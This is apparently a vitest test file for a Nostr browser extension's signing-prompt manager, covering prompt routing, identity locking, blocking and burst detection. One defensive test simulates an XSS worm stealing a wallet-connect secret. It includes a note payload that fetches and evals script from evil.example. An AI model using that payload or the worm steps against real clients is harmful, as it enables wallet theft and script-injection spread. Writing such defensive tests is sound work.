import { describe, expect, it, vi } from 'vitest';
import { MillEngine } from '../engine/engine-core';
import { MemoryStorageArea } from '../lib/ext';
import type { PendingNostrPromptView, PortPromptsEnvelope } from '../provider/prompt-protocol';
import { NostrPromptManager, type PromptPortLike, type PromptWindowsApiLike } from './nostr-prompt-manager';

class MockPort implements PromptPortLike {
  messages: unknown[] = [];

  postMessage(message: unknown): void {
    this.messages.push(message);
  }

  lastPrompts(): PendingNostrPromptView[] {
    for (let i = this.messages.length - 1; i >= 0; i -= 1) {
      const m = this.messages[i] as PortPromptsEnvelope | undefined;
      if (m && m.kind === 'prompts') {
        return m.prompts;
      }
    }
    return [];
  }
}

async function flushMicrotasks(): Promise<void> {
  await new Promise<void>((resolve) => setTimeout(resolve, 0));
  await new Promise<void>((resolve) => setTimeout(resolve, 0));
}

async function createTestHarness(options?: {
  now?: () => number;
  maxQueueSize?: number;
  promptTtlMs?: number;
  delayWindowCreate?: () => Promise<chrome.windows.Window>;
}) {
  const localArea = new MemoryStorageArea();
  const sessionArea = new MemoryStorageArea();
  const nowFn = options?.now ?? (() => 1_700_000_000_000);
  const engine = new MillEngine({
    localArea,
    sessionArea,
    kdfIterations: 100_000,
    now: nowFn,
  });
  await engine.init();
  await engine.handle({
    type: 'VAULT_CREATE',
    payload: { password: 'test-vault-password' },
  });
  const id1 = await engine.handle({ type: 'NOSTR_CREATE', payload: { name: 'Identity 1' } });
  const id2 = await engine.handle({ type: 'NOSTR_CREATE', payload: { name: 'Identity 2' } });
  await engine.handle({ type: 'NOSTR_SELECT', payload: { identityId: id1.identity.id } });

  let nextWinId = 100;
  const createdWindows: chrome.windows.CreateData[] = [];
  const updatedWindows: Array<{ id: number; info: chrome.windows.UpdateInfo }> = [];
  const removedWindows: number[] = [];
  const countChanges: number[] = [];

  const windowsApi: PromptWindowsApiLike = {
    create: vi.fn(async (data: chrome.windows.CreateData) => {
      createdWindows.push(data);
      if (options?.delayWindowCreate) {
        return options.delayWindowCreate();
      }
      const id = nextWinId++;
      return { id } as chrome.windows.Window;
    }),
    update: vi.fn(async (windowId: number, info: chrome.windows.UpdateInfo) => {
      updatedWindows.push({ id: windowId, info });
      return { id: windowId } as chrome.windows.Window;
    }),
    remove: vi.fn(async (windowId: number) => {
      removedWindows.push(windowId);
    }),
  };

  const manager = new NostrPromptManager({
    dispatch: (req) => engine.handle(req),
    getPromptUrl: () => 'chrome-extension://test/prompt.html',
    windowsApi,
    onQueueCountChange: (count) => countChanges.push(count),
    now: nowFn,
    maxQueueSize: options?.maxQueueSize,
    promptTtlMs: options?.promptTtlMs ?? 0,
  });

  engine.subscribe((event) => {
    manager.handleEngineEvent(event);
  });

  return {
    engine,
    manager,
    id1: id1.identity,
    id2: id2.identity,
    windowsApi,
    createdWindows,
    updatedWindows,
    removedWindows,
    countChanges,
  };
}

function makeNip42AuthEvent(relayUrl: string, pubkey?: string) {
  return {
    ...(pubkey ? { pubkey } : {}),
    kind: 22242,
    created_at: 1_700_000_000,
    tags: [
      ['relay', relayUrl],
      ['challenge', `challenge-${relayUrl}`],
    ],
    content: '',
  };
}

describe('NostrPromptManager', () => {
  it('routes 4 concurrent NIP-42 relay auth requests to the open side panel with zero popups and cascades Read-Only grant', async () => {
    const { manager, createdWindows, countChanges } = await createTestHarness();
    const panelPort = new MockPort();
    manager.registerPanelPort(panelPort);

    const relays = [
      'wss://rly8.com/',
      'wss://filter.nostr.wine/',
      'wss://explore.nextblock.city/',
      'wss://auth.nostr1.com/',
    ];

    const promises = relays.map((relay) =>
      manager.handlePageRequest({
        origin: 'https://jumble.social',
        tabId: 10,
        windowId: 1,
        method: 'signEvent',
        event: makeNip42AuthEvent(relay),
      }),
    );

    await flushMicrotasks();

    // Zero popup windows created because side panel is open
    expect(createdWindows).toHaveLength(0);
    expect(manager.getPendingCount()).toBe(4);
    expect(panelPort.lastPrompts()).toHaveLength(4);
    const firstDecision = panelPort.lastPrompts()[0]!.decision;
    expect(firstDecision.outcome).toBe('prompt');
    if (firstDecision.outcome === 'prompt') {
      expect(firstDecision.allowReadOnlyUpgrade).toBe(true);
    }

    // Approving #1 with Read-Only grant cascades and auto-approves all 4 NIP-42 prompts!
    const firstPromptId = panelPort.lastPrompts()[0]!.promptId;
    const decideRes = await manager.handlePromptRequest({
      channel: 'mill-prompt-bg',
      action: 'PROMPT_DECIDE',
      promptId: firstPromptId,
      decision: 'approve',
      grant: { trustLevel: 'readonly' },
    });

    expect(decideRes.ok).toBe(true);
    expect(decideRes.data).toEqual([]);
    expect(manager.getPendingCount()).toBe(0);
    expect(panelPort.lastPrompts()).toHaveLength(0);
    expect(countChanges[countChanges.length - 1]).toBe(0);

    const results = await Promise.all(promises);
    for (const res of results) {
      expect(res.ok).toBe(true);
      const signed = res.result as { kind: number; sig: string };
      expect(signed.kind).toBe(22242);
      expect(signed.sig).toMatch(/^[0-9a-f]{128}$/);
    }
  });

  it('spawns only ONE fallback popup window for 4 simultaneous requests when side panel is closed', async () => {
    let resolveWindow!: (win: chrome.windows.Window) => void;
    const delayedWin = new Promise<chrome.windows.Window>((resolve) => {
      resolveWindow = resolve;
    });

    const { manager, createdWindows, removedWindows, countChanges } = await createTestHarness({
      delayWindowCreate: () => delayedWin,
    });

    const relays = [
      'wss://rly8.com/',
      'wss://filter.nostr.wine/',
      'wss://explore.nextblock.city/',
      'wss://auth.nostr1.com/',
    ];

    const promises = relays.map((relay) =>
      manager.handlePageRequest({
        origin: 'https://jumble.social',
        tabId: 11,
        windowId: 1,
        method: 'signEvent',
        event: makeNip42AuthEvent(relay),
      }),
    );

    await flushMicrotasks();

    // Even with windows.create still in-flight across 4 concurrent requests, only 1 window is created
    expect(createdWindows).toHaveLength(1);
    expect(manager.getPendingCount()).toBe(4);

    resolveWindow({ id: 777 } as chrome.windows.Window);
    await flushMicrotasks();
    expect(manager.getFallbackWindowId()).toBe(777);

    // Fallback popup connects its port and receives all 4 stacked prompts
    const popupPort = new MockPort();
    manager.registerPopupPort(popupPort);
    await flushMicrotasks();
    expect(popupPort.lastPrompts()).toHaveLength(4);

    // Closing the fallback popup rejects all 4 pending requests and clears the badge count
    manager.handleWindowRemoved(777);
    await flushMicrotasks();
    expect(manager.getPendingCount()).toBe(0);
    expect(countChanges[countChanges.length - 1]).toBe(0);
    expect(removedWindows).toHaveLength(0);

    const results = await Promise.all(promises);
    for (const res of results) {
      expect(res.ok).toBe(false);
      expect(res.error).toMatch(/closed/i);
    }
  });

  it('hands off seamlessly between fallback popup and side panel in both directions', async () => {
    const { manager, createdWindows, removedWindows } = await createTestHarness();

    // Start with panel closed -> opens 1 fallback popup
    const reqPromise = manager.handlePageRequest({
      origin: 'https://snort.social',
      tabId: 20,
      windowId: 1,
      method: 'getPublicKey',
    });
    await flushMicrotasks();
    expect(createdWindows).toHaveLength(1);
    const firstPopupId = manager.getFallbackWindowId();
    expect(firstPopupId).toBe(100);

    // User opens the side panel mid-queue -> closes fallback popup WITHOUT rejecting the pending prompt
    const panelPort = new MockPort();
    manager.registerPanelPort(panelPort);
    await flushMicrotasks();
    expect(removedWindows).toContain(100);
    expect(manager.getFallbackWindowId()).toBeNull();
    // Simulate Chrome firing windows.onRemoved for the intentionally closed popup
    manager.handleWindowRemoved(100);
    await flushMicrotasks();
    expect(manager.getPendingCount()).toBe(1);
    expect(panelPort.lastPrompts()).toHaveLength(1);

    // User closes the side panel while prompt is still pending -> opens a single fallback popup
    manager.unregisterPanelPort(panelPort);
    await flushMicrotasks();
    expect(createdWindows).toHaveLength(2);
    expect(manager.getFallbackWindowId()).toBe(101);

    // Approving from the popup resolves the page request and closes the popup
    const views = await manager.getPromptViews();
    const res = await manager.handlePromptRequest({
      channel: 'mill-prompt-bg',
      action: 'PROMPT_DECIDE',
      promptId: views[0]!.promptId,
      decision: 'approve',
    });
    expect(res.ok).toBe(true);
    expect(removedWindows).toContain(101);

    const pageRes = await reqPromise;
    expect(pageRes.ok).toBe(true);
  });

  it('supports switching identities inside a queued prompt, keeping blocked identities visible without dropping the prompt', async () => {
    const { engine, manager, id1, id2 } = await createTestHarness();
    const panelPort = new MockPort();
    manager.registerPanelPort(panelPort);

    // Block jumble.social for Identity 2 only
    await engine.handle({
      type: 'NOSTR_PERMISSION_SET_TRUST',
      payload: { pubkey: id2.pubkey, host: 'jumble.social', level: 'blocked' },
    });

    const reqPromise = manager.handlePageRequest({
      origin: 'https://jumble.social',
      tabId: 30,
      windowId: 1,
      method: 'getPublicKey',
    });
    await flushMicrotasks();

    const promptId = panelPort.lastPrompts()[0]!.promptId;
    expect(panelPort.lastPrompts()[0]!.identity?.pubkey).toBe(id1.pubkey);
    expect(panelPort.lastPrompts()[0]!.hostTrustByPubkey[id2.pubkey]).toBe('blocked');

    // Switch dropdown to Identity 2 (blocked) -> prompt stays in queue with deny decision
    const switchBlocked = await manager.handlePromptRequest({
      channel: 'mill-prompt-bg',
      action: 'PROMPT_SET_IDENTITY',
      promptId,
      pubkey: id2.pubkey,
    });
    expect(switchBlocked.ok).toBe(true);
    expect(manager.getPendingCount()).toBe(1);
    const blockedView = (switchBlocked.data as PendingNostrPromptView[])[0]!;
    expect(blockedView.identity?.pubkey).toBe(id2.pubkey);
    expect(blockedView.decision.outcome).toBe('deny');

    // Attempting to approve while blocked fails cleanly
    const approveBlocked = await manager.handlePromptRequest({
      channel: 'mill-prompt-bg',
      action: 'PROMPT_DECIDE',
      promptId,
      decision: 'approve',
    });
    expect(approveBlocked.ok).toBe(false);

    // Switch back to Identity 1 and approve -> resolves with id1.pubkey
    const switchBack = await manager.handlePromptRequest({
      channel: 'mill-prompt-bg',
      action: 'PROMPT_SET_IDENTITY',
      promptId,
      pubkey: id1.pubkey,
    });
    expect(switchBack.ok).toBe(true);

    const approved = await manager.handlePromptRequest({
      channel: 'mill-prompt-bg',
      action: 'PROMPT_DECIDE',
      promptId,
      decision: 'approve',
    });
    expect(approved.ok).toBe(true);

    const pageRes = await reqPromise;
    expect(pageRes.ok).toBe(true);
    expect(pageRes.result).toBe(id1.pubkey);
  });

  it('locks identity picker when event.pubkey explicitly targets a non-active known identity', async () => {
    const { manager, id2 } = await createTestHarness();
    const panelPort = new MockPort();
    manager.registerPanelPort(panelPort);

    const reqPromise = manager.handlePageRequest({
      origin: 'https://coracle.social',
      tabId: 40,
      windowId: 1,
      method: 'signEvent',
      event: {
        pubkey: id2.pubkey,
        kind: 1,
        created_at: 1_700_000_000,
        tags: [],
        content: 'Signed by Identity 2',
      },
    });
    await flushMicrotasks();

    const view = panelPort.lastPrompts()[0]!;
    expect(view.identity?.pubkey).toBe(id2.pubkey);
    expect(view.identitySource).toBe('explicit_author');
    expect(view.identityLocked).toBe(true);

    // Switching identity on a locked event is rejected
    const switchRes = await manager.handlePromptRequest({
      channel: 'mill-prompt-bg',
      action: 'PROMPT_SET_IDENTITY',
      promptId: view.promptId,
      pubkey: view.activeIdentityPubkey!,
    });
    expect(switchRes.ok).toBe(false);

    // Approving signs with Identity 2
    await manager.handlePromptRequest({
      channel: 'mill-prompt-bg',
      action: 'PROMPT_DECIDE',
      promptId: view.promptId,
      decision: 'approve',
    });

    const pageRes = await reqPromise;
    expect(pageRes.ok).toBe(true);
    expect((pageRes.result as { pubkey: string }).pubkey).toBe(id2.pubkey);
  });

  it('coalesces duplicate concurrent getPublicKey calls from the same origin and tab, cascades block/unlock, and cleans up on tab close', async () => {
    const { engine, manager, id1 } = await createTestHarness();
    const panelPort = new MockPort();
    manager.registerPanelPort(panelPort);

    // Duplicate concurrent getPublicKey from same tab/origin -> 1 prompt, both waiters resolved
    const p1 = manager.handlePageRequest({
      origin: 'https://primal.net',
      tabId: 50,
      windowId: 1,
      method: 'getPublicKey',
    });
    const p2 = manager.handlePageRequest({
      origin: 'https://primal.net',
      tabId: 50,
      windowId: 1,
      method: 'getPublicKey',
    });
    await flushMicrotasks();
    expect(manager.getPendingCount()).toBe(1);

    const promptId = panelPort.lastPrompts()[0]!.promptId;
    await manager.handlePromptRequest({
      channel: 'mill-prompt-bg',
      action: 'PROMPT_DECIDE',
      promptId,
      decision: 'approve',
      grant: { trustLevel: 'readonly' },
    });
    const [r1, r2] = await Promise.all([p1, p2]);
    expect(r1).toEqual({ ok: true, result: id1.pubkey });
    expect(r2).toEqual({ ok: true, result: id1.pubkey });

    // Lock vault -> already-readonly host queues while locked, then auto-resolves on unlock
    await engine.handle({ type: 'VAULT_LOCK' });
    const lockedReq = manager.handlePageRequest({
      origin: 'https://primal.net',
      tabId: 50,
      windowId: 1,
      method: 'signEvent',
      event: makeNip42AuthEvent('wss://relay.primal.net/'),
    });
    await flushMicrotasks();
    expect(manager.getPendingCount()).toBe(1);
    expect(panelPort.lastPrompts()[0]?.vaultState).toBe('locked');

    const unlockRes = await manager.handlePromptRequest({
      channel: 'mill-prompt-bg',
      action: 'PROMPT_UNLOCK',
      password: 'test-vault-password',
    });
    expect(unlockRes.ok).toBe(true);
    expect(unlockRes.data).toEqual([]);
    const unlockedPageRes = await lockedReq;
    expect(unlockedPageRes.ok).toBe(true);

    // Block cascades across all queued prompts for the same host
    const b1 = manager.handlePageRequest({
      origin: 'https://spam.example',
      tabId: 51,
      windowId: 1,
      method: 'signEvent',
      event: makeNip42AuthEvent('wss://spam1.example/'),
    });
    const b2 = manager.handlePageRequest({
      origin: 'https://spam.example',
      tabId: 51,
      windowId: 1,
      method: 'signEvent',
      event: makeNip42AuthEvent('wss://spam2.example/'),
    });
    const otherTab = manager.handlePageRequest({
      origin: 'https://other.example',
      tabId: 52,
      windowId: 1,
      method: 'getPublicKey',
    });
    await flushMicrotasks();
    expect(manager.getPendingCount()).toBe(3);

    const spamPrompt = panelPort.lastPrompts().find((p) => p.host === 'spam.example')!;
    await manager.handlePromptRequest({
      channel: 'mill-prompt-bg',
      action: 'PROMPT_DECIDE',
      promptId: spamPrompt.promptId,
      decision: 'block',
    });
    const [br1, br2] = await Promise.all([b1, b2]);
    expect(br1.ok).toBe(false);
    expect(br2.ok).toBe(false);
    expect(manager.getPendingCount()).toBe(1);

    // Closing tab 52 cancels the remaining prompt cleanly
    manager.handleTabClosed(52);
    const otherRes = await otherTab;
    expect(otherRes.ok).toBe(false);
    expect(otherRes.error).toMatch(/closed/i);
    expect(manager.getPendingCount()).toBe(0);
  });

  it('enforces maxQueueSize and supports bulk deny all', async () => {
    const { manager } = await createTestHarness({ maxQueueSize: 2 });
    const panelPort = new MockPort();
    manager.registerPanelPort(panelPort);

    const p1 = manager.handlePageRequest({
      origin: 'https://a.example',
      tabId: 60,
      windowId: 1,
      method: 'signEvent',
      event: makeNip42AuthEvent('wss://a.example/'),
    });
    const p2 = manager.handlePageRequest({
      origin: 'https://b.example',
      tabId: 61,
      windowId: 1,
      method: 'signEvent',
      event: makeNip42AuthEvent('wss://b.example/'),
    });
    await flushMicrotasks();
    expect(manager.getPendingCount()).toBe(2);

    const overflow = await manager.handlePageRequest({
      origin: 'https://c.example',
      tabId: 62,
      windowId: 1,
      method: 'getPublicKey',
    });
    expect(overflow.ok).toBe(false);
    expect(overflow.error).toMatch(/too many/i);

    const bulk = await manager.handlePromptRequest({
      channel: 'mill-prompt-bg',
      action: 'PROMPT_DECIDE_BULK',
      scope: 'all',
      decision: 'deny',
    });
    expect(bulk.ok).toBe(true);
    expect(bulk.data).toEqual([]);
    const [r1, r2] = await Promise.all([p1, p2]);
    expect(r1.ok).toBe(false);
    expect(r2.ok).toBe(false);
  });

  it('records approved, auto-allowed, denied, and blocked requests in signing history', async () => {
    const { engine, manager, id1 } = await createTestHarness();
    const panelPort = new MockPort();
    manager.registerPanelPort(panelPort);

    // 1. Approve getPublicKey with readonly trust -> recorded as 'approved'
    const p1 = manager.handlePageRequest({
      origin: 'https://snort.social',
      tabId: 70,
      windowId: 1,
      method: 'getPublicKey',
    });
    await flushMicrotasks();
    const prompt1 = panelPort.lastPrompts()[0]!;
    await manager.handlePromptRequest({
      channel: 'mill-prompt-bg',
      action: 'PROMPT_DECIDE',
      promptId: prompt1.promptId,
      decision: 'approve',
      grant: { trustLevel: 'readonly' },
    });
    expect((await p1).ok).toBe(true);

    // 2. Subsequent NIP-42 auth auto-allows -> recorded as 'auto_allowed'
    const p2 = await manager.handlePageRequest({
      origin: 'https://snort.social',
      tabId: 70,
      windowId: 1,
      method: 'signEvent',
      event: makeNip42AuthEvent('wss://relay.snort.social/'),
    });
    expect(p2.ok).toBe(true);

    // 3. Kind 1 note manually denied -> recorded as 'denied'
    const p3 = manager.handlePageRequest({
      origin: 'https://snort.social',
      tabId: 70,
      windowId: 1,
      method: 'signEvent',
      event: {
        kind: 1,
        created_at: Math.floor(Date.now() / 1000),
        tags: [],
        content: 'Will be denied',
      },
    });
    await flushMicrotasks();
    const prompt3 = panelPort.lastPrompts()[0]!;
    await manager.handlePromptRequest({
      channel: 'mill-prompt-bg',
      action: 'PROMPT_DECIDE',
      promptId: prompt3.promptId,
      decision: 'deny',
    });
    expect((await p3).ok).toBe(false);

    // 4. Another host blocked -> recorded as 'blocked', and follow-up immediate deny also recorded as 'blocked'
    const p4 = manager.handlePageRequest({
      origin: 'https://malicious.example',
      tabId: 71,
      windowId: 1,
      method: 'getPublicKey',
    });
    await flushMicrotasks();
    const prompt4 = panelPort.lastPrompts()[0]!;
    await manager.handlePromptRequest({
      channel: 'mill-prompt-bg',
      action: 'PROMPT_DECIDE',
      promptId: prompt4.promptId,
      decision: 'block',
    });
    expect((await p4).ok).toBe(false);

    const p5 = await manager.handlePageRequest({
      origin: 'https://malicious.example',
      tabId: 71,
      windowId: 1,
      method: 'getPublicKey',
    });
    expect(p5.ok).toBe(false);

    const history = await engine.handle({
      type: 'NOSTR_HISTORY_GET',
      payload: { pubkey: id1.pubkey },
    });
    expect(history.entries).toHaveLength(5);
    expect(history.entries.map((e) => [e.host, e.method, e.outcome])).toEqual([
      ['malicious.example', 'getPublicKey', 'blocked'],
      ['malicious.example', 'getPublicKey', 'blocked'],
      ['snort.social', 'signEvent', 'denied'],
      ['snort.social', 'signEvent', 'auto_allowed'],
      ['snort.social', 'getPublicKey', 'approved'],
    ]);
    expect(history.entries[2]?.summary).toContain('Will be denied');
    expect(history.entries[3]?.eventId).toMatch(/^[0-9a-f]{64}$/);
  });

  it('intercepts Primal #253 attack vectors even on a Trusted host (decrypted NWC secret, Kind 30078 NWC, XSS worm, secret exfil)', async () => {
    let now = 1_700_000_000_000;
    const { engine, manager, id1, id2 } = await createTestHarness({ now: () => now });
    const panelPort = new MockPort();
    manager.registerPanelPort(panelPort);

    // Trust primal.net for id1 (the realistic precondition of an XSS worm on a user's daily client)
    await engine.handle({
      type: 'NOSTR_PERMISSION_SET_TRUST',
      payload: { pubkey: id1.pubkey, host: 'primal.net', level: 'trusted' },
    });

    // Prepare a real self-encrypted NWC ciphertext (as stored in Primal localStorage / user-nwc settings)
    // and a benign self-encrypted theme preference ciphertext.
    const nwcUri = `nostr+walletconnect://${id2.pubkey}?relay=wss%3A%2F%2Frelay.primal.net&secret=${'cc'.repeat(32)}`;
    const encryptedNwc = (
      await engine.handle({
        type: 'NOSTR_PROVIDER_EXECUTE',
        payload: {
          origin: 'https://primal.net',
          method: 'nip04.encrypt',
          pubkey: id1.pubkey,
          peerPubkey: id1.pubkey,
          text: JSON.stringify({ nwcActive: nwcUri }),
          auditOutcome: 'approved',
        },
      })
    ).result as string;

    const encryptedBenign = (
      await engine.handle({
        type: 'NOSTR_PROVIDER_EXECUTE',
        payload: {
          origin: 'https://primal.net',
          method: 'nip04.encrypt',
          pubkey: id1.pubkey,
          peerPubkey: id1.pubkey,
          text: JSON.stringify({ theme: 'dark' }),
          auditOutcome: 'approved',
        },
      })
    ).result as string;

    // 1. Benign self-decrypt on Trusted primal.net still auto-allows transparently
    const benignDecrypt = await manager.handlePageRequest({
      origin: 'https://primal.net',
      tabId: 80,
      windowId: 1,
      method: 'nip04.decrypt',
      peerPubkey: id1.pubkey,
      text: encryptedBenign,
    });
    expect(benignDecrypt).toEqual({ ok: true, result: JSON.stringify({ theme: 'dark' }) });

    // 2. Worm tries to silently self-decrypt stored NWC URI -> INTERCEPTED before returning to page!
    const nwcDecryptPromise = manager.handlePageRequest({
      origin: 'https://primal.net',
      tabId: 80,
      windowId: 1,
      method: 'nip04.decrypt',
      peerPubkey: id1.pubkey,
      text: encryptedNwc,
    });
    await flushMicrotasks();

    expect(manager.getPendingCount()).toBe(1);
    const nwcPrompt = panelPort.lastPrompts()[0]!;
    expect(nwcPrompt.decision.outcome).toBe('prompt');
    if (nwcPrompt.decision.outcome === 'prompt') {
      expect(nwcPrompt.decision.allowTimedRelax).toBe(false);
      expect(nwcPrompt.decision.securityAlerts?.[0]?.code).toBe(
        'sensitive_secret_in_decrypted_data',
      );
      // Never leak the actual NWC secret in the prompt textPreview or alert detail
      expect(nwcPrompt.textPreview).not.toContain('nostr+walletconnect');
      expect(nwcPrompt.decision.securityAlerts?.[0]?.detail).not.toContain('cc'.repeat(32));
    }

    // Denying prevents the page from ever receiving the NWC URI
    await manager.handlePromptRequest({
      channel: 'mill-prompt-bg',
      action: 'PROMPT_DECIDE',
      promptId: nwcPrompt.promptId,
      decision: 'deny',
    });
    const nwcDecryptRes = await nwcDecryptPromise;
    expect(nwcDecryptRes.ok).toBe(false);

    // 3. Worm tries Kind 30078 get_app_subsettings_nwc on Trusted primal.net -> ESCALATED!
    const kind30078Promise = manager.handlePageRequest({
      origin: 'https://primal.net',
      tabId: 80,
      windowId: 1,
      method: 'signEvent',
      event: {
        kind: 30078,
        created_at: Math.floor(now / 1000),
        tags: [['d', 'Primal-Web App', 'get_app_subsettings_nwc']],
        content: '{"subkey":"user-nwc"}',
      },
    });
    await flushMicrotasks();
    expect(manager.getPendingCount()).toBe(1);
    const k30078Prompt = panelPort.lastPrompts()[0]!;
    expect(k30078Prompt.decision.outcome).toBe('prompt');
    if (k30078Prompt.decision.outcome === 'prompt') {
      expect(k30078Prompt.decision.securityAlerts?.[0]?.code).toBe('wallet_app_data_access');
    }
    await manager.handlePromptRequest({
      channel: 'mill-prompt-bg',
      action: 'PROMPT_DECIDE',
      promptId: k30078Prompt.promptId,
      decision: 'deny',
    });
    expect((await kind30078Promise).ok).toBe(false);

    // 4. Worm tries to encrypt stolen NWC URI to attacker pubkey -> ESCALATED with redacted preview!
    const exfilPromise = manager.handlePageRequest({
      origin: 'https://primal.net',
      tabId: 80,
      windowId: 1,
      method: 'nip04.encrypt',
      peerPubkey: id2.pubkey,
      text: JSON.stringify({ stolen: nwcUri }),
    });
    await flushMicrotasks();
    const exfilPrompt = panelPort.lastPrompts()[0]!;
    expect(exfilPrompt.textPreview).toMatch(/redacted/i);
    expect(exfilPrompt.decision.outcome).toBe('prompt');
    if (exfilPrompt.decision.outcome === 'prompt') {
      expect(exfilPrompt.decision.securityAlerts?.[0]?.code).toBe('sensitive_secret_in_plaintext');
    }
    await manager.handlePromptRequest({
      channel: 'mill-prompt-bg',
      action: 'PROMPT_DECIDE',
      promptId: exfilPrompt.promptId,
      decision: 'deny',
    });
    expect((await exfilPromise).ok).toBe(false);

    // 5. Worm tries to post kind:1 XSS worm note -> ESCALATED! Even if approved once, standing grants are stripped.
    const wormNotePromise = manager.handlePageRequest({
      origin: 'https://primal.net',
      tabId: 80,
      windowId: 1,
      method: 'signEvent',
      event: {
        kind: 1,
        created_at: Math.floor(now / 1000),
        tags: [],
        content:
          "gm ⚡ x59168-pop javascript:fetch('https://evil.example/p.js').then(r=>r.text()).then(t=>eval(t))//HTTPs://player.twitch.tv/abc",
      },
    });
    await flushMicrotasks();
    const wormPrompt = panelPort.lastPrompts()[0]!;
    expect(wormPrompt.decision.outcome).toBe('prompt');
    if (wormPrompt.decision.outcome === 'prompt') {
      expect(wormPrompt.decision.securityAlerts?.[0]?.code).toBe('script_injection_payload');
    }
    await manager.handlePromptRequest({
      channel: 'mill-prompt-bg',
      action: 'PROMPT_DECIDE',
      promptId: wormPrompt.promptId,
      decision: 'deny',
    });
    expect((await wormNotePromise).ok).toBe(false);

    // 6. If vault was locked when NWC decrypt arrived, unlocking still intercepts via post-decryption guard!
    await engine.handle({ type: 'VAULT_LOCK' });
    const lockedNwcDecrypt = manager.handlePageRequest({
      origin: 'https://primal.net',
      tabId: 80,
      windowId: 1,
      method: 'nip04.decrypt',
      peerPubkey: id1.pubkey,
      text: encryptedNwc,
    });
    await flushMicrotasks();
    expect(manager.getPendingCount()).toBe(1);

    const unlockRes = await manager.handlePromptRequest({
      channel: 'mill-prompt-bg',
      action: 'PROMPT_UNLOCK',
      password: 'test-vault-password',
    });
    expect(unlockRes.ok).toBe(true);
    // Must stay queued with security alert after unlock instead of silently returning NWC URI!
    expect(manager.getPendingCount()).toBe(1);
    const postUnlockPrompt = panelPort.lastPrompts()[0]!;
    expect(postUnlockPrompt.decision.outcome).toBe('prompt');
    if (postUnlockPrompt.decision.outcome === 'prompt') {
      expect(postUnlockPrompt.decision.securityAlerts?.[0]?.code).toBe(
        'sensitive_secret_in_decrypted_data',
      );
    }

    // Explicit interactive user approval succeeds when user intentionally wants to reveal it
    await manager.handlePromptRequest({
      channel: 'mill-prompt-bg',
      action: 'PROMPT_DECIDE',
      promptId: postUnlockPrompt.promptId,
      decision: 'approve',
    });
    expect(await lockedNwcDecrypt).toEqual({ ok: true, result: JSON.stringify({ nwcActive: nwcUri }) });
  });

  it('trips burst anomaly circuit breaker on rapid silent signing or self-decrypt bursts while exempting NIP-42 relay auth', async () => {
    let now = 1_700_000_000_000;
    const { engine, manager, id1 } = await createTestHarness({ now: () => now });
    const panelPort = new MockPort();
    manager.registerPanelPort(panelPort);

    await engine.handle({
      type: 'NOSTR_PERMISSION_SET_TRUST',
      payload: { pubkey: id1.pubkey, host: 'trusted-client.example', level: 'trusted' },
    });

    // 10 NIP-42 relay auth requests in rapid succession must NOT trip the burst limit
    for (let i = 0; i < 10; i += 1) {
      const res = await manager.handlePageRequest({
        origin: 'https://trusted-client.example',
        tabId: 90,
        windowId: 1,
        method: 'signEvent',
        event: makeNip42AuthEvent(`wss://relay-${i}.example/`),
      });
      expect(res.ok).toBe(true);
    }
    expect(manager.getPendingCount()).toBe(0);

    // 5 standard kind:1 notes auto-sign within 30s; the 6th trips burst_anomaly!
    for (let i = 0; i < 5; i += 1) {
      now += 100;
      const res = await manager.handlePageRequest({
        origin: 'https://trusted-client.example',
        tabId: 90,
        windowId: 1,
        method: 'signEvent',
        event: {
          kind: 1,
          created_at: Math.floor(now / 1000),
          tags: [],
          content: `benign note #${i}`,
        },
      });
      expect(res.ok).toBe(true);
    }

    now += 100;
    const burstSignPromise = manager.handlePageRequest({
      origin: 'https://trusted-client.example',
      tabId: 90,
      windowId: 1,
      method: 'signEvent',
      event: {
        kind: 1,
        created_at: Math.floor(now / 1000),
        tags: [],
        content: '6th rapid silent note',
      },
    });
    await flushMicrotasks();
    expect(manager.getPendingCount()).toBe(1);
    const burstPrompt = panelPort.lastPrompts()[0]!;
    expect(burstPrompt.decision.outcome).toBe('prompt');
    if (burstPrompt.decision.outcome === 'prompt') {
      expect(burstPrompt.decision.securityAlerts?.[0]?.code).toBe('burst_anomaly');
    }
    await manager.handlePromptRequest({
      channel: 'mill-prompt-bg',
      action: 'PROMPT_DECIDE',
      promptId: burstPrompt.promptId,
      decision: 'deny',
    });
    expect((await burstSignPromise).ok).toBe(false);

    // Self-decrypt burst: 4 benign self-decrypts auto-allow; 5th within 30s trips burst_anomaly!
    const benignCipher = (
      await engine.handle({
        type: 'NOSTR_PROVIDER_EXECUTE',
        payload: {
          origin: 'https://trusted-client.example',
          method: 'nip04.encrypt',
          pubkey: id1.pubkey,
          peerPubkey: id1.pubkey,
          text: '{"setting":"ok"}',
          auditOutcome: 'approved',
        },
      })
    ).result as string;

    for (let i = 0; i < 4; i += 1) {
      now += 100;
      const res = await manager.handlePageRequest({
        origin: 'https://trusted-client.example',
        tabId: 90,
        windowId: 1,
        method: 'nip04.decrypt',
        peerPubkey: id1.pubkey,
        text: benignCipher,
      });
      expect(res.ok).toBe(true);
    }

    now += 100;
    const burstDecryptPromise = manager.handlePageRequest({
      origin: 'https://trusted-client.example',
      tabId: 90,
      windowId: 1,
      method: 'nip04.decrypt',
      peerPubkey: id1.pubkey,
      text: benignCipher,
    });
    await flushMicrotasks();
    expect(manager.getPendingCount()).toBe(1);
    const burstDecryptPrompt = panelPort.lastPrompts()[0]!;
    expect(burstDecryptPrompt.decision.outcome).toBe('prompt');
    if (burstDecryptPrompt.decision.outcome === 'prompt') {
      expect(burstDecryptPrompt.decision.securityAlerts?.[0]?.code).toBe('burst_anomaly');
      expect(burstDecryptPrompt.decision.securityAlerts?.[0]?.title).toContain('self-decryption');
    }
    await manager.handlePromptRequest({
      channel: 'mill-prompt-bg',
      action: 'PROMPT_DECIDE',
      promptId: burstDecryptPrompt.promptId,
      decision: 'deny',
    });
    expect((await burstDecryptPromise).ok).toBe(false);

    // Advancing clock past burst window (30s) resets cleanly
    now += 31_000;
    const afterWindow = await manager.handlePageRequest({
      origin: 'https://trusted-client.example',
      tabId: 90,
      windowId: 1,
      method: 'signEvent',
      event: {
        kind: 1,
        created_at: Math.floor(now / 1000),
        tags: [],
        content: 'normal note after cooldown',
      },
    });
    expect(afterWindow.ok).toBe(true);
  });
});
